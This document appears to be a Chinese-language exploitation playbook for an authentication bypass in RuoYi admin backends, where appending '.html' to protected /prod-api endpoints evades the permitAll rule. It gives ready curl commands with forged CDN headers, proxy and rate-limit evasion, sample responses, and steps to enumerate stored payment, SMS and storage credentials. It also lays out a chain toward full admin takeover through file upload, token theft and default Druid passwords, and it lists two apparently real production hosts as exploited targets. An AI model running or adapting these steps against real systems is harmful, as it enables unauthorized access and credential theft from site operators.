# RuoYi / 若依 `/prod-api` 的 `/**/*.html` GET permitAll 绕过

## 1. 原理

RuoYi 出厂的 `SecurityConfig` 里有一条静态资源放行：

```java
.antMatchers(HttpMethod.GET, "/**/*.html").permitAll()
```

站方常把整条规则原样留下（本意只是让 `/doc.html`、`/swagger-ui.html`、`/druid/*.html` 这类文档页免登录）。而 RuoYi 的 JWT/令牌过滤器按**原始 requestURI** 判断，
`filterRegistrationBean` 之外的 Spring Security 授权链也是对 URI 做 ant 匹配——
因此只要路径末尾是 `.html`，请求在过滤器层就被判为"静态资源"放过，继续往下走到的却是 Spring MVC 的管理控制器。

MVC 侧匹配方式决定了 `.html` 的落点（两种都证明绕过成立）：

| 控制器写法 | 现象 |
|---|---|
| `@GetMapping("/system/config/configKey/{configKey}")` | 后缀被剥离或作为键名一部分，返回业务 JSON（`code:200`） |
| `@GetMapping("/system/user/{userId}")` | 后缀被最后一段变量吃下（`userId="list.html"`）→ `Failed to convert String to Long` 500，**已进入 handler** |

判据的核心永远是"非 401"，不要依赖具体返回内容。

## 2. 前置条件

- 目标为 RuoYi / 若依 前后端分离站，网关前缀 `/prod-api`（指纹：`GET /prod-api/captchaImage` 返回 `{"code":200,"img":"...","uuid":"..."}`；XYAdmin 皮肤主页 `title=XYAdmin`）。
- 前端有 CDN/WAF 时，请求需带站点要求的伪头（本族实测要求 `Visitorid: <32hex>`、`Scheme: https`、`Timestamp: <epoch_ms>`），否则直接被边缘拒。
- 零账号、零 Cookie、零 Token。
- 必须直连：`curl --noproxy '*'`（走录制/mitm 代理会被边缘以 TLS decode_error 断开，是最常见的假阴性）。
- 站点有动态风控时，请求间隔 ≥ 12s。

## 3. 复现（三发对照）

```bash
T='https://<TARGET>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36'
VID="$(openssl rand -hex 16)"; TS="$(date +%s%3N)"
H=(-H "Visitorid: $VID" -H "Scheme: https" -H "Timestamp: $TS" -A "$UA")

# ① 基线：受保护管理接口，不带后缀 → 鉴权过滤器统一拦截
curl -sk --noproxy '*' --path-as-is "${H[@]}" \
  "$T/prod-api/system/config/configKey/dsSwitch" -D- -o-

# ② 只追加 .html → 绕过过滤器，未鉴权命中管理配置读取控制器
curl -sk --noproxy '*' --path-as-is "${H[@]}" \
  "$T/prod-api/system/config/configKey/dsSwitch.html" -D- -o-

# ③ 换纯数值型 @PathVariable 接口，证明是过滤器级通用绕过
curl -sk --noproxy '*' --path-as-is "${H[@]}" \
  "$T/prod-api/system/user/list.html" -D- -o-
```

实测回显形态（已脱敏）：

```
① HTTP/1.1 200
   {"code":401,"msg":"请重新登录","data":{"value":"logout","error":"请重新登录"}}      # 101B，与任意不存在路径一致

② HTTP/1.1 200   Content-Type: application/json
   {"code":200,"msg":"操作成功","data":{"value":""},"duration":1}

③ HTTP/1.1 200
   {"code":500,"msg":"Failed to convert value of type 'java.lang.String' to required type 'java.lang.Long'; For input string: \"list.html\""}
```

旁证（说明规则确实覆盖 `/**/*.html`）：
`/prod-api/swagger-ui.html`、`/doc.html`、`/profile/test.html`、`/druid/index.html` 返回 Spring Boot 错误 JSON（HTTP 500，`Content-Disposition: inline;filename=f.txt`），
而 `/prod-api/v2/api-docs`、`/v3/api-docs`、`/swagger-resources`、`/actuator/health|env`、`/profile/` 一律 401/101B。

## 4. 成立后怎么用

1. **只读面枚举（安全、无副作用）**：把 RuoYi 标准只读接口批量加 `.html` 拉数据
   - `system/config/configKey/<key>` —— 单个参数键值
   - `system/config/configList`、`system/notice/list`、`system/dict/data/type/<type>`、`system/menu/...`
   - 拿到 200 即视为非预期读取，可用于**配置凭据泄露**（第三方支付、短信、OSS、地图 key 等常存 sys_config）。
2. **写面判定**：写接口不带 `.html` 仍 401；带 `.html` 时优先只用 `OPTIONS` 看 `Allow` 头，或用不存在的 id（如 `999999999`）做无副作用探测，**不要拿真实记录试写**。
3. 与 RuoYi 其他面联动：`/prod-api/common/upload` 零凭据上传（同源可回读 HTML → 读 localStorage 里的 token）、`/prod-api/captchaImage` 验证码不校验、`/druid/` 默认口令，三者与本条组合可直接走到后台接管与数据库面。

## 5. 失败排查

| 现象 | 原因 |
|---|---|
| 000 / TLS decode_error / 返回代理页 | 没加 `--noproxy '*'`，或该站必须 `--resolve` 钉源站 |
| 全部 401（含带 .html） | 站点已把该规则收窄为具体文件名白名单；本轴失效 |
| 带 .html 返回 404 BasicError | Spring Boot 2.6+ + PathPatternParser，且该路由末段是**固定字面量**（后缀既不剥离也不匹配）；仅"末段为 `{var}`"的路由还可能吃得下 |
| 带 .html 返回 405 + Allow | 已过过滤器，但 handler 只映射其他 HTTP 方法 → 是"绕过成立"的正面证据，不是失败 |
| 返回 200 但 `data.value` 为空串 | **不是失败**。KEY 在该站未初始化。换 key（sys.user.initPassword / sys.account.captchaEnabled / 支付·短信·OSS 类）或换只读接口继续枚举 |
| 几百毫秒内连续请求被统一拒 | 触发站点动态"非法请求"门禁，退避并 ≥12s/发 |
| .HTML / %2Ehtml / 非末段 .html | 大小写与位置敏感，通常不放行，别耗请求 |

## 6. 取证纪律

- 全程 GET，零写入、零真实业务触发（涉及支付的站尤其如此）。
- 每发保留 `-D-` 的完整响应头与 `x-request-id`，便于与基线逐字节对照。
- 只对**自己的**授权目标使用；本条只描述鉴权层绕过的判定方法，不包含任何写操作步骤。

## 7. 多实例台账（同一原语、同栈克隆站）

| 实例 | finding | 站/栈 | 关键回显 | 结论 |
|---|---|---|---|---|
| ① | 238 | xcy.jnrc8.com（RuoYi 风格 /prod-api，第三方收银台） | `configKey/dsSwitch.html` → 200 `{"code":200,...,"value":""}`；去后缀 → 401；`system/user/list.html` → 500 类型转换 | 绕过成立 + 打到 handler |
| ② | 267 | xdp.jnrc8.com（**同栈克隆站**，XYAdmin 皮肤，`/prod-api` 同网关） | `configKey/sys.user.initPassword.html` → 200 `{"code":200,"data":{"value":""}}`；去后缀同 key → 401 `请重新登录`；`sys.account.captchaEnabled.html` → 200 code:200 | 绕过成立，两 key 值为空（本站未初始化），未取到明文口令 |

要点：
- **同栈克隆站要一起打**。同一套源码/同一网关，SecurityConfig 规则原样复制，一站点亮另一站几乎必中；本族两站都复现了。
- `GET /prod-api/` 直接回 `{"code":200,"data":{"value":"<出口IP>"}}`，是这条栈的一个廉价指纹（会回显客户端出口 IP），可用来确认"是不是同一套网关"。
- 该原语可推广到**任何末段为 String 的 GET 控制器**做未鉴权管理数据枚举（configKey、dict type、notice、菜单树等）；末段为 Long 的则降级为 500 类型转换报错，同样算进入 handler。